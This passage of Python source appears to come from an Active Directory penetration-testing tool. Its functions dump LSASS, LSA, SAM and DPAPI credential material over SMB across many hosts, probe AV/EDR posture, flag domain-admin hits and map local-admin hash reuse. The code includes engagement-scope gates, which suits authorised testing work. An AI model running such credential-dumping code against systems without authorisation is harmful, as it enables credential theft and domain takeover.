        elapsed=0.0,
    )

    from adscan_internal.cli.machine_account_persist import persist_machine_account_credential

    for acct, nt in stored:
        if acct.endswith("$"):
            # Machine account: persist with AES key derivation.
            persist_machine_account_credential(
                shell,
                domain=domain,
                machine_account=acct,
                nt_hash=nt,
                kerberos_password=result.machine_account_kerberos_password,
                dc_hostname=pdc_hostname,
                trusted_manual_validation=True,
                ensure_fresh_kerberos_ticket=False,
                prompt_for_user_privs_after=False,
                credential_origin="backup_operators",
                skip_hash_cracking=True,
                verify_credential=False,
            )
        else:
            _persist_dumped_credential(
                shell,
                domain,
                acct,
                nt,
                skip_hash_cracking=False,
                prompt_for_user_privs_after=False,
                credential_origin="sam_dump",
            )


def run_secretsdump_registries(
    shell: Any,
    *,
    domain: str,
    sam_path: str | None = None,
    system_path: str | None = None,
) -> None:
    """Reject secretsdump.py registry parsing after native migration."""
    _ = (shell, domain, sam_path, system_path)
    print_error(
        "secretsdump.py registry parsing has been removed. "
        "Use the native registry dump parser instead."
    )


def run_dump_lsass(
    shell: Any,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    islocal: str | None = None,  # kept for future extensions
) -> None:
    """Dump LSASS using the native async SMB stack only."""
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dumplsass"):
        return
    if _is_bulk_dump_target(host):
        hosts = _resolve_native_bulk_hosts(shell, domain=domain, requested_host=host)
        with _temporary_dump_creds(
            shell,
            domain=domain,
            username=username,
            secret=password,
            islocal=islocal,
        ):
            _native_execute_dump_lsass_bulk(shell, domain=domain, hosts=hosts)
        return

    if not _explicit_native_dump_supported(
        host=host, username=username, secret=password
    ):
        print_warning(
            "Native LSASS dump requires a single host and explicit credentials. "
            "For bulk LSASS dumping use 'All' or a valid targets file."
        )
        return

    marked_host = mark_sensitive(host, "hostname")
    print_info(f"Dumping LSASS from host {marked_host} with native async SMB")
    with _temporary_dump_creds(
        shell,
        domain=domain,
        username=username,
        secret=password,
        islocal=islocal,
    ):
        execute_dump_lsass(shell, "", domain, host)


def _parse_lsass_pypykatz_credentials(output: str) -> list[tuple[str, str]]:
    """Extract username/NTLM pairs from pypykatz minidump output."""
    return [
        (cred.username, cred.nt_hash) for cred in parse_pypykatz_credentials(output)
    ]


def run_dump_lsa(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
    islocal: str,
    include_machine_accounts: bool = True,
) -> None:
    """Dump LSA secrets over SMB using the native async SMB stack only."""
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dumplsa"):
        return
    if _is_bulk_dump_target(host) and not _ensure_pro_for_all_hosts_dump(
        shell, dump_label="LSA"
    ):
        return

    is_multi_host_target = _is_bulk_dump_target(host)
    dump_output = _dump_output_path(
        domains_dir=shell.domains_dir,
        domain=domain,
        dump_kind="lsa",
        requested_host=host,
    )

    operation_details = {
        "Domain": domain,
        "Target": "All Hosts" if is_multi_host_target else host,
        "Username": username,
        "Auth Type": "Domain" if islocal == "false" else "Local",
        "Output": dump_output,
    }

    print_operation_header("LSA Secrets Dump", details=operation_details, icon="🔓")

    if is_multi_host_target:
        hosts = _resolve_native_bulk_hosts(shell, domain=domain, requested_host=host)
        with _temporary_dump_creds(
            shell,
            domain=domain,
            username=username,
            secret=password,
            islocal=islocal,
        ):
            _native_execute_dump_lsa_bulk(
                shell,
                domain=domain,
                hosts=hosts,
                auth_username=username,
                include_machine_accounts=include_machine_accounts,
            )
        return

    if not _explicit_native_dump_supported(
        host=host, username=username, secret=password
    ):
        print_warning(
            "Native LSA dump requires a single host and explicit credentials. "
            "For bulk LSA dumping use 'All' or a valid targets file."
        )
        return

    with _temporary_dump_creds(
        shell,
        domain=domain,
        username=username,
        secret=password,
        islocal=islocal,
    ):
        execute_dump_lsa(
            shell,
            "",
            domain,
            host,
            auth_username=username,
            include_machine_accounts=include_machine_accounts,
        )


def run_dump_sam(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
    islocal: str,
) -> None:
    """Dump SAM database over SMB using the native async SMB stack only."""
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dumpsam"):
        return
    if _is_bulk_dump_target(host) and not _ensure_pro_for_all_hosts_dump(
        shell, dump_label="SAM"
    ):
        return

    is_multi_host_target = _is_bulk_dump_target(host)
    dump_output = _dump_output_path(
        domains_dir=shell.domains_dir,
        domain=domain,
        dump_kind="sam",
        requested_host=host,
    )

    operation_details = {
        "Domain": domain,
        "Target": "All Hosts" if is_multi_host_target else host,
        "Username": username,
        "Auth Type": "Domain" if islocal == "false" else "Local",
        "Output": dump_output,
    }

    print_operation_header("SAM Database Dump", details=operation_details, icon="💾")

    if is_multi_host_target:
        hosts = _resolve_native_bulk_hosts(shell, domain=domain, requested_host=host)
        with _temporary_dump_creds(
            shell,
            domain=domain,
            username=username,
            secret=password,
            islocal=islocal,
        ):
            _native_execute_dump_sam_bulk(
                shell,
                domain=domain,
                hosts=hosts,
                auth_username=username,
            )
        return

    if not _explicit_native_dump_supported(
        host=host, username=username, secret=password
    ):
        print_warning(
            "Native SAM dump requires a single host and explicit credentials. "
            "For bulk SAM dumping use 'All' or a valid targets file."
        )
        return

    with _temporary_dump_creds(
        shell,
        domain=domain,
        username=username,
        secret=password,
        islocal=islocal,
    ):
        execute_dump_sam(shell, "", domain, host, auth_username=username)


def run_dump_sam_winrm(
    shell: Any, *, domain: str, username: str, password: str, host: str
) -> None:
    """WinRM SAM dumping is disabled until a native WinRM backend exists."""
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dumpsam"):
        return
    _ = (shell, domain, username, password, host)
    print_warning(
        "WinRM SAM dumping previously depended on an external command. "
        "It is disabled until the native WinRM dump backend is implemented."
    )


def run_dump_dpapi(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
    islocal: str,
) -> None:
    """Dump DPAPI material over SMB using the native async SMB stack only."""
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dumpdpapi"):
        return
    if _is_bulk_dump_target(host) and not _ensure_pro_for_all_hosts_dump(
        shell, dump_label="DPAPI"
    ):
        return

    is_multi_host_target = _is_bulk_dump_target(host)
    dump_output = _dump_output_path(
        domains_dir=shell.domains_dir,
        domain=domain,
        dump_kind="dpapi",
        requested_host=host,
    )

    operation_details = {
        "Domain": domain,
        "Target": "All Hosts" if is_multi_host_target else host,
        "Username": username,
        "Auth Type": "Domain" if islocal == "false" else "Local",
        "Output": dump_output,
    }

    print_operation_header(
        "DPAPI Credentials Dump", details=operation_details, icon="🔐"
    )

    if is_multi_host_target:
        hosts = _resolve_native_bulk_hosts(shell, domain=domain, requested_host=host)
        with _temporary_dump_creds(
            shell,
            domain=domain,
            username=username,
            secret=password,
            islocal=islocal,
        ):
            _native_execute_dump_dpapi_bulk(shell, domain=domain, hosts=hosts)
        return

    if not _explicit_native_dump_supported(
        host=host, username=username, secret=password
    ):
        print_warning(
            "Native DPAPI dump requires a single host and explicit credentials. "
            "For bulk DPAPI dumping use 'All' or a valid targets file."
        )
        return

    with _temporary_dump_creds(
        shell,
        domain=domain,
        username=username,
        secret=password,
        islocal=islocal,
    ):
        execute_dump_dpapi(shell, "", domain, host, auth_username=username)


def execute_dump_registries(shell: Any, command: str, domain: str) -> None:
    """Reject external registry dump command execution after native migration."""
    _ = (shell, command, domain)
    print_error(
        "External registry dump execution has been removed. "
        "Use run_dump_registries(), which uses native async RRP."
    )


def _native_workspace_dir(shell: Any, domain: str) -> str:
    """Resolve the SMB workspace directory for native dump downloads."""
    domains_dir = getattr(shell, "domains_dir", None) or ""
    return domain_relpath(domains_dir, domain, "smb")


def _native_host_workspace_dir(shell: Any, domain: str, host: str) -> str:
    """Resolve a per-host workspace directory for concurrent native downloads."""
    token = _dump_target_token(host)
    return os.path.join(_native_workspace_dir(shell, domain), "native_bulk", token)


async def _run_native_dump_batch(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
    dump_kind: str,
) -> list[tuple[str, Any]]:
    """Run one native dump method concurrently across hosts.

    Includes a pre-flight TCP probe on port 445 to skip offline hosts before
    paying the SMB + dump cost (especially important for LSASS which can spend
    30s+ in remote-registry timeouts on an unreachable target).
    """
    hosts = _dump_targets_in_scope(
        shell, hosts, domain=domain, what=f"{dump_kind.upper()} bulk dump"
    ).allowed
    if hosts:
        reach = await filter_reachable_hosts(hosts, port=445, scope_surface=_DUMP_SCOPE_SURFACE)
        print_reachability_summary(reach, service_label="SMB", console=_CONSOLE)
        if not reach.reachable:
            render_no_reachable_panel(
                reach,
                operation_label=f"{dump_kind.upper()} Bulk Dump",
                console=_CONSOLE,
            )
            return []
        hosts = list(reach.reachable)

    concurrency = _native_dump_concurrency(dump_kind)
    semaphore = _paced_semaphore(concurrency)
    # The hosts passed the engagement scope at the start of the batch: each is
    # asked about again right before its dump (a host kept out gets no result).
    batch_gate = host_contact_gate(
        shell,
        hosts,
        surface=_DUMP_SCOPE_SURFACE,
        what=f"{dump_kind.upper()} bulk dump",
        domain=domain,
    )

    async def _run_one(host: str) -> tuple[str, Any] | None:
        async with semaphore:
            if not await asyncio.to_thread(batch_gate.admits, host):
                return None
            svc = NativeDumpService()
            config = _build_smb_config_from_shell(shell, host, domain)
            workspace_dir = _native_host_workspace_dir(shell, domain, host)
            if dump_kind == "sam":
                result = await svc.dump_sam(config, workspace_dir=workspace_dir)
            elif dump_kind == "lsa":
                result = await svc.dump_lsa(config, workspace_dir=workspace_dir)
            elif dump_kind == "dpapi":
                result = await svc.dump_dpapi_backup_keys(config)
            elif dump_kind == "lsass":
                result = await svc.dump_lsass(
                    config,
                    workspace_dir=workspace_dir,
                    prefer_backend="auto",
                )
            else:
                raise ValueError(f"Unsupported native dump kind: {dump_kind}")
            return host, result

    outcomes = await asyncio.gather(*(_run_one(host) for host in hosts))
    return [outcome for outcome in outcomes if outcome is not None]


async def _run_native_dump_batch_live(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
    dump_kind: str,
    on_result: Any,  # Callable[[str, Any], tuple[int, list[str]]]
    should_stop: Any = None,
    coverage: SweepCoverage | None = None,
) -> list[tuple[str, Any]]:
    """Generic live bulk runner over a stoppable fan-out.

    Honours the scan control plane: after a stop (``should_stop``, default the
    running step's) no new host is dumped, hosts in flight get a short grace,
    and only the dumped hosts are returned; ``coverage`` names the rest.

    Streams ✓/✗ status lines and credential rows as each host completes
    instead of waiting for the full gather to finish.

    ``on_result(host, result)`` is called for each successful host and must
    return ``(n_findings, display_lines)``. ``n_findings`` is used in the status
    line, display_lines are printed as credential rows below it.

    Includes a pre-flight TCP probe on port 445 to skip offline hosts. Bulk
    dumps are the highest-value pre-flight target: a single LSASS attempt
    against an offline workstation can waste 30s+ in remote-registry timeouts.
    """

    # Engagement scope first: an excluded host gets neither the 445 probe below
    # nor a dump, and is never counted as targeted or failed.
    scope = _dump_targets_in_scope(
        shell, hosts, domain=domain, what=f"{dump_kind.upper()} bulk dump"
    )
    note_outside_scope(coverage, scope.refused_items)
    hosts = scope.allowed

    # Pre-flight reachability filter: skip offline hosts before paying the
    # SMB + remote-registry cost. Critical at corporate scale where 30-50% of
    # workstations may be powered off at any moment.
    if hosts:
        reach = await filter_reachable_hosts(hosts, port=445, scope_surface=_DUMP_SCOPE_SURFACE)
        print_reachability_summary(reach, service_label="SMB", console=_CONSOLE)
        if not reach.reachable:
            render_no_reachable_panel(
                reach,
                operation_label=f"{dump_kind.upper()} Bulk Dump",
                console=_CONSOLE,
            )
            return []
        hosts = list(reach.reachable)

    _CONSOLE.print(f"  {ENDPOINT_POSTURE_BADGE_LEGEND}\n")

    concurrency = _native_dump_concurrency(dump_kind)
    semaphore = _paced_semaphore(concurrency)
    all_results: list[tuple[str, Any]] = []
    # Per-host endpoint posture, observed on the way into each dump. Kept in
    # a side map rather than widened into the result tuple, which callers and
    # the summary renderers already destructure as ``(host, result)``.
    host_posture: dict[str, Any] = {}

    async def _run_one(host: str) -> tuple[str, Any]:
        async with semaphore:
            svc = NativeDumpService()
            config = _build_smb_config_from_shell(shell, host, domain)
            ws = _native_host_workspace_dir(shell, domain, host)
            # Observe (and thereby persist) this host's AV/EDR posture before
            # the dump. ``announce=False``: a campaign must not print a panel
            # per host, so the posture rides the per-host status line below as
            # a badge instead. Cheap at scale — a host already fingerprinted
            # during collection is a cache hit, which does not re-probe and
            # does not rewrite the inventory.
            host_posture[host] = await probe_endpoint_posture(
                config,
                dump_label=dump_kind.upper(),
                host=host,
                shell=shell,
                announce=False,
            )
            if dump_kind == "sam":
                result = await svc.dump_sam(config, workspace_dir=ws)
            elif dump_kind == "lsa":
                result = await svc.dump_lsa(config, workspace_dir=ws)
            elif dump_kind == "dpapi":
                result = await svc.dump_dpapi_backup_keys(config)
            else:
                raise ValueError(
                    f"Unsupported dump kind for live runner: {dump_kind!r}"
                )
            return host, result

    with Progress(
        SpinnerColumn(style=_ICE),
        BarColumn(bar_width=28, style=_MUTED, complete_style=_ICE),
        MofNCompleteColumn(),
        TextColumn("[{task.percentage:>3.0f}%]", style=_MUTED),
        TimeElapsedColumn(),
        console=_CONSOLE,
        transient=False,
    ) as prog:
        task_id = prog.add_task("", total=len(hosts))

        async def _run_and_show(target: str) -> tuple[str, Any]:
            # Streams each host as it completes (credentials are recorded by
            # ``on_result`` right away, so a stop keeps every host already done).
            host, result = await _run_one(target)
            all_results.append((host, result))
            prog.advance(task_id)

            badge = endpoint_posture_badge(host_posture.get(host))
            badge_cell = f"  {badge}" if badge else ""

            if getattr(result, "success", False):
                n, lines = on_result(host, result)
                label = f"[{_ICE}]{n} finding{'s' if n != 1 else ''}[/{_ICE}]"
                _CONSOLE.print(
                    f"  [{_ACID}]✓[/{_ACID}] [{_MUTED}]{host}[/{_MUTED}]"
                    f"  {label}{badge_cell}"
                )
                for line in lines:
                    _CONSOLE.print(line)
            else:
                err = str(getattr(result, "error", "") or "")[:70]
                _CONSOLE.print(
                    f"  [{_LAVA}]✗[/{_LAVA}] [{_MUTED}]{host}[/{_MUTED}]"
                    f"  [{_MUTED}]{err}[/{_MUTED}]{badge_cell}"
                )
            return host, result

        outcome = await run_stoppable_fanout(
            hosts,
            _run_and_show,
            concurrency=concurrency,
            should_stop=should_stop,
            # A long sweep: each chunk is prepared and each host judged again
            # right before its dump (the partition above is from the start).
            before_item=fanout_scope_gate(
                shell, hosts, surface=_DUMP_SCOPE_SURFACE, domain=domain
            ),
        )
    if coverage is not None:
        coverage.absorb(outcome, hosts)
    return all_results


def _render_bulk_summary(
    dump_kind: str,
    results: list[tuple[str, Any]],
    finding_count: int,
    *,
    domain: str | None = None,
) -> None:
    """Premium Rich Panel summary replacing the old print_info_table approach.

    ``domain`` is threaded to :func:`_render_bulk_next_hint` so the
    follow-up suggestion (e.g. ``attack_paths {domain} owned``) renders
    with the live domain rather than a placeholder. Optional with a
    ``None`` default so legacy call sites keep compiling — but every
    bulk dump entrypoint should pass it.
    """
    total = len(results)
    succeeded = sum(1 for _, r in results if getattr(r, "success", False))
    failed = total - succeeded
    failed_list = [
        (h, str(getattr(r, "error", "") or "")[:80])
        for h, r in results
        if not getattr(r, "success", False)
    ]

    lines = [
        f"[{_MUTED}]  Hosts     [/{_MUTED}] [{_ICE}]{total}[/{_ICE}] targeted"
        f"  [{_ACID}]{succeeded}[/{_ACID}] ok"
        f"  [{_LAVA}]{failed}[/{_LAVA}] failed",
        f"[{_MUTED}]  Findings  [/{_MUTED}] [{_ACID}]{finding_count}[/{_ACID}]",
    ]
    border = _ACID if finding_count > 0 else (_AMBER if succeeded > 0 else _LAVA)
    title_color = _ACID if finding_count > 0 else _AMBER
    verdict_glyph = "✓" if finding_count > 0 else "○"
    verdict_label = "Complete" if finding_count > 0 else "No Findings"
    title = f"[bold {title_color}]{verdict_glyph}  {dump_kind.upper()} {verdict_label}[/bold {title_color}]"
    _CONSOLE.print(
        Panel("\n".join(lines), title=title, border_style=border, padding=(0, 1))
    )

    if failed_list:
        fail_table = Table(
            box=rbox.SIMPLE,
            show_header=True,
            header_style=f"bold {_MUTED}",
            pad_edge=False,
        )
        fail_table.add_column("Host", style=_MUTED)
        fail_table.add_column("Error", style=_LAVA)
        for h, err in failed_list[:20]:
            fail_table.add_row(mark_sensitive(h, "hostname"), err)
        _CONSOLE.print(fail_table)

    _render_bulk_next_hint(
        dump_kind,
        finding_count=finding_count,
        succeeded=succeeded,
        domain=domain,
    )


async def _run_lsass_campaign_async(
    shell: Any,
    hosts: list[str],
    domain: str,
    workspace_dir: str,
    method_name: str,
    intel: "EdrIntelligence",
    should_stop: Any = None,
    coverage: SweepCoverage | None = None,
) -> list[_LsassCampaignResult]:
    """Async LSASS bulk campaign with live progress and per-host credential streaming.

    Results display as hosts finish rather than waiting for the slowest host.
    Credentials are saved to shell in-flight, so a stop (``should_stop``,
    default the running step's) keeps every host already dumped; ``coverage``
    names the hosts it left undumped.
    """
    scope = _dump_targets_in_scope(shell, hosts, domain=domain, what="LSASS bulk dump")
    note_outside_scope(coverage, scope.refused_items)
    hosts = scope.allowed
    concurrency = _native_dump_concurrency("lsass")
    semaphore = _paced_semaphore(concurrency)
    _creds = getattr(shell, "current_creds", None) or {}
    auth_username: str | None = str(_creds.get("username") or "").strip() or None
    campaign_results: list[_LsassCampaignResult] = []

    async def _run_one(host: str) -> _LsassCampaignResult:
        async with semaphore:
            config = _build_smb_config_from_shell(shell, host, domain)
            host_ws = _native_host_workspace_dir(shell, domain, host)
            orch = LsassDumpOrchestrator(
                scratch_dir=host_ws,
                progress_cb=lambda _s, _d: None,
            )
            result = await orch.run(
                config=config,
                workspace_dir=host_ws,
                intel=intel,
                preferred_method=method_name,
            )
            if not result.success or not result.dump_result:
                return _LsassCampaignResult(
                    host=host,
                    success=False,
                    cred_count=0,
                    has_da_hint=False,
                    method_used=method_name,
                    error=(result.error or "failed")[:80],
                )
            creds = result.dump_result.credentials
            return _LsassCampaignResult(
                host=host,
                success=True,
                cred_count=len(creds),
                has_da_hint=any(
                    _lsass_is_da_hint(c.username) for c in creds if c.username
                ),
                method_used=result.method_used,
                error=None,
            ), creds

    # Wrap to carry credentials alongside the result dataclass
    async def _run_one_with_creds(host: str) -> tuple[_LsassCampaignResult, tuple]:
        out = await _run_one(host)
        if isinstance(out, tuple):
            return out
        return out, ()

    with Progress(
        SpinnerColumn(style=_ICE),
        BarColumn(bar_width=28, style=_MUTED, complete_style=_ICE),
        MofNCompleteColumn(),
        TextColumn("[{task.percentage:>3.0f}%]", style=_MUTED),
        TimeElapsedColumn(),
        console=_CONSOLE,
        transient=False,
    ) as prog:
        task_id = prog.add_task("", total=len(hosts))

        async def _run_and_show(target: str) -> None:
            r, creds = await _run_one_with_creds(target)
            campaign_results.append(r)
            prog.advance(task_id)

            if r.success:
                da_marker = f"  [{_AMBER}]⚡ DA[/{_AMBER}]" if r.has_da_hint else ""
                _CONSOLE.print(
                    f"  [{_ACID}]✓[/{_ACID}] [{_MUTED}]{r.host}[/{_MUTED}]"
                    f"  [{_ICE}]{r.cred_count} cred{'s' if r.cred_count != 1 else ''}[/{_ICE}]"
                    f"  [{_MUTED}]{r.method_used}[/{_MUTED}]{da_marker}"
                )
                for cred in creds:
                    secret = cred.nt_hash or cred.lm_hash or cred.sha1 or ""
                    account = (
                        f"{cred.domain}\\{cred.username}"
                        if cred.domain
                        else cred.username
                    )
                    if account and secret:
                        _CONSOLE.print(
                            f"    [{_MUTED}][LSASS][/{_MUTED}]  "
                            f"[{_ACID}]{account}[/{_ACID}]"
                            f"  [{_MUTED}]→  {secret[:32]}[/{_MUTED}]"
                        )
                        try:
                            _persist_dumped_credential(
                                shell,
                                domain or cred.domain,
                                cred.username,
                                secret,
                                source_steps=_build_dump_source_steps(
                                    domain=domain,
                                    dump_kind="LSASS",
                                    host=r.host,
                                    auth_username=auth_username,
                                    credential_username=cred.username,
                                    secret=secret,
                                    source_protocol="smb",
                                ),
                                skip_hash_cracking=False,
                                verify_credential=False,
                                prompt_for_user_privs_after=False,
                                ensure_fresh_kerberos_ticket=False,
                                ui_silent=True,
                                credential_origin="lsass_dump",
                            )
                        except Exception as exc:
                            telemetry.capture_exception(exc)
                            print_exception(exception=exc)
            else:
                _CONSOLE.print(
                    f"  [{_LAVA}]✗[/{_LAVA}] [{_MUTED}]{r.host}[/{_MUTED}]"
                    f"  [{_MUTED}]{r.error or ''}[/{_MUTED}]"
                )

        outcome = await run_stoppable_fanout(
            hosts,
            _run_and_show,
            concurrency=concurrency,
            should_stop=should_stop,
            # A long sweep: each chunk is prepared and each host judged again
            # right before its dump (the partition above is from the start).
            before_item=fanout_scope_gate(
                shell, hosts, surface=_DUMP_SCOPE_SURFACE, domain=domain
            ),
        )
    if coverage is not None:
        coverage.absorb(outcome, hosts)
    return campaign_results


def _print_native_bulk_result_summary(
    *,
    dump_kind: str,
    total_hosts: int,
    successful_hosts: int,
    finding_count: int,
    failed_hosts: list[tuple[str, str]],
) -> None:
    """Render a compact native bulk dump summary."""
    rows = [
        {
            "Dump": dump_kind.upper(),
            "Hosts": total_hosts,
            "Succeeded": successful_hosts,
            "Failed": len(failed_hosts),
            "Findings": finding_count,
        }
    ]
    print_info_table(
        rows,
        ["Dump", "Hosts", "Succeeded", "Failed", "Findings"],
        title="Native Async Dump Summary",
    )
    if failed_hosts:
        failure_rows = [
            {"Host": mark_sensitive(host, "hostname"), "Error": error}
            for host, error in failed_hosts[:15]
        ]
        print_info_table(failure_rows, ["Host", "Error"], title="Native Dump Failures")


def _native_execute_dump_sam_bulk(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
    auth_username: str | None,
) -> None:
    """Live SAM bulk campaign with inline admin badges and post-dump reuse matrix.

    Each credential is tagged with ``[ADM]`` (local admin) or ``[usr]`` based on
    SAMR BUILTIN\\Administrators membership enumerated during the dump itself.
    Cross-host reuse is computed by pure data matching at the end (no extra
    network round-trips, since the admin flag was set during extraction.
    """
    if not hosts:
        print_warning("No targets for SAM campaign.")
        return

    _ = auth_username  # legacy parameter kept for compatibility
    bulk_summary: dict[str, dict[str, Any]] = {}
    bulk_credentials: dict[tuple[str, str, bool], dict[str, Any]] = {}
    finding_count = 0
    admin_finding_count = 0

    def _on_result(host: str, result: Any) -> tuple[int, list[str]]:
        nonlocal finding_count, admin_finding_count
        lines: list[str] = []
        n = 0
        for cred in getattr(result, "credentials", ()):
            ok, _ = _should_include_for_reuse_validation(
                username=cred.username, rid=str(cred.rid), nt_hash=cred.nt_hash
            )
            if not ok:
                continue
            n += 1
            finding_count += 1
            is_admin = bool(getattr(cred, "is_local_admin", False))
            if is_admin:
                admin_finding_count += 1
            _record_bulk_finding(
                bulk_summary, host=host, username=cred.username, is_hash=True
            )
            _record_bulk_credential(
                bulk_credentials,
                username=cred.username,
                credential=cred.nt_hash,
                is_hash=True,
                host=host,
            )
            badge = _SAM_ADM_BADGE if is_admin else _SAM_USR_BADGE
            user_color = _LAVA if is_admin else _ACID
            lines.append(
                f"    [{_MUTED}][SAM][/{_MUTED}]  {badge}"
                f"  [bold {user_color}]{cred.username}[/bold {user_color}]"
                f"  [{_MUTED}]→  {cred.nt_hash[:32]}[/{_MUTED}]"
            )
        return n, lines

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  SAM Campaign[/bold {_ICE}]"
        f"  [{_MUTED}]{len(hosts)} hosts[/{_MUTED}]\n"
    )
    coverage = SweepCoverage()
    with sweep_step("sam_bulk_dump", label="SAM bulk dump") as step:
        results = _run_native_async(
            _run_native_dump_batch_live(
                shell, domain=domain, hosts=hosts, dump_kind="sam",
                on_result=_on_result,
                should_stop=step.should_stop,
                coverage=coverage,
            )
        )
        _CONSOLE.print()
        _persist_bulk_sam_local_credentials(
            shell, domain=domain, credentials=bulk_credentials
        )
        _print_bulk_summary(dump_kind="SAM", summary=bulk_summary)
        _render_bulk_summary("SAM", results, finding_count, domain=domain)
        finish_sweep_step(step, coverage)
        announce_not_checked(label="SAM bulk dump", coverage=coverage)

    # Post-dump reuse matrix: pure data match, no network. Highlights
    # credentials that grant local admin on multiple hosts.
    matrix = _build_local_admin_reuse_matrix(results)
    if matrix:
        attack_steps = sum(len(hosts_list) for hosts_list in matrix.values())
        _CONSOLE.print()
        _render_sam_reuse_matrix(matrix, attack_steps_generated=attack_steps)


def _native_execute_dump_lsa_bulk(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
    auth_username: str | None,
    include_machine_accounts: bool,
) -> None:
    """Live LSA bulk campaign: streams machine-account hashes as each host completes."""
    if not hosts:
        print_warning("No targets for LSA campaign.")
        return

    bulk_summary: dict[str, dict[str, Any]] = {}
    bulk_credentials: dict[tuple[str, str, bool], dict[str, Any]] = {}
    finding_count = 0

    def _on_result(host: str, result: Any) -> tuple[int, list[str]]:
        nonlocal finding_count
        machine_hash = getattr(result, "machine_account_nt_hash", None)
        if not machine_hash:
            return 0, []
        # The machine account belongs to the host that was dumped, and a
        # campaign frequently addresses hosts by IP, where a naive first-label
        # split yields "10$". Ask the host, then the workspace.
        machine_user, reason = _resolve_dumped_machine_account(
            shell,
            domain=domain,
            host=host,
            computer_name=getattr(result, "computer_name", None),
        )
        if not machine_user:
            print_info_debug(f"[lsa] {host}: machine account unattributed: {reason}")
            return 0, [
                f"    [{_MUTED}][LSA][/{_MUTED}]"
                f"  [{_AMBER}]{host}[/{_AMBER}]"
                f"  [{_MUTED}]→  machine account hash recovered, host could not be named[/{_MUTED}]"
            ]
        finding_count += 1
        _record_bulk_finding(
            bulk_summary, host=host, username=machine_user, is_hash=True
        )
        _record_bulk_credential(
            bulk_credentials,
            username=machine_user,
            credential=machine_hash,
            is_hash=True,
            host=host,
        )
        line = (
            f"    [{_MUTED}][LSA][/{_MUTED}]"
            f"  [{_ACID}]{machine_user}[/{_ACID}]"
            f"  [{_MUTED}]→  {machine_hash[:32]}[/{_MUTED}]"
        )
        return 1, [line]

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  LSA Campaign[/bold {_ICE}]"
        f"  [{_MUTED}]{len(hosts)} hosts[/{_MUTED}]\n"
    )
    coverage = SweepCoverage()
    with sweep_step("lsa_bulk_dump", label="LSA bulk dump") as step:
        results = _run_native_async(
            _run_native_dump_batch_live(
                shell, domain=domain, hosts=hosts, dump_kind="lsa",
                on_result=_on_result,
                should_stop=step.should_stop,
                coverage=coverage,
            )
        )
        _CONSOLE.print()
        _persist_bulk_credentials(
            shell,
            domain=domain,
            dump_kind="LSA",
            auth_username=auth_username,
            credentials=bulk_credentials,
            include_machine_accounts=include_machine_accounts,
        )
        _print_bulk_summary(dump_kind="LSA", summary=bulk_summary)
        _render_bulk_summary("LSA", results, finding_count, domain=domain)
        finish_sweep_step(step, coverage)
        announce_not_checked(label="LSA bulk dump", coverage=coverage)


def _native_execute_dump_dpapi_bulk(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
) -> None:
    """Live DPAPI bulk campaign: streams backup key GUIDs as each host completes."""
    if not hosts:
        print_warning("No targets for DPAPI campaign.")
        return

    finding_count = 0

    def _on_result(host: str, result: Any) -> tuple[int, list[str]]:
        nonlocal finding_count
        keys = getattr(result, "backup_keys", ())
        finding_count += len(keys)
        lines = [
            f"    [{_MUTED}][DPAPI][/{_MUTED}]"
            f"  [{_ICE}]{key.guid}[/{_ICE}]"
            f"  [{_MUTED}]{len(key.key_bytes)} bytes[/{_MUTED}]"
            for key in keys
        ]
        return len(keys), lines

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  DPAPI Campaign[/bold {_ICE}]"
        f"  [{_MUTED}]{len(hosts)} hosts[/{_MUTED}]\n"
    )
    coverage = SweepCoverage()
    with sweep_step("dpapi_bulk_dump", label="DPAPI bulk dump") as step:
        results = _run_native_async(
            _run_native_dump_batch_live(
                shell, domain=domain, hosts=hosts, dump_kind="dpapi",
                on_result=_on_result,
                should_stop=step.should_stop,
                coverage=coverage,
            )
        )
        _CONSOLE.print()
        _render_bulk_summary("DPAPI", results, finding_count, domain=domain)
        finish_sweep_step(step, coverage)
        announce_not_checked(label="DPAPI bulk dump", coverage=coverage)


def _native_execute_dump_lsass_bulk(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
) -> None:
    """Intelligent LSASS bulk campaign: smart targeting → sample fingerprint → live sweep."""
    if not hosts:
        print_warning("No targets for LSASS campaign.")
        return

    workspace_dir = _native_workspace_dir(shell, domain)
    intel = EdrIntelligence(workspace_dir)

    # Engagement scope before anything is contacted (the sample fingerprint
    # below connects to the first target): one partition over every candidate,
    # the resolved list and the domain controllers the smart targeting adds.
    smart_hosts, tier_label = _lsass_smart_targets(shell, domain)
    candidates = list(dict.fromkeys([*smart_hosts, *hosts]))
    in_scope = {
        str(host).strip().lower()
        for host in _dump_targets_in_scope(
            shell, candidates, domain=domain, what="LSASS bulk dump"
        ).allowed
    }
    hosts = [host for host in hosts if str(host).strip().lower() in in_scope]
    # Smart targeting: DCs first, fall back to the full resolved list
    dc_hosts = [host for host in smart_hosts if str(host).strip().lower() in in_scope]
    if not dc_hosts:
        dc_hosts = hosts
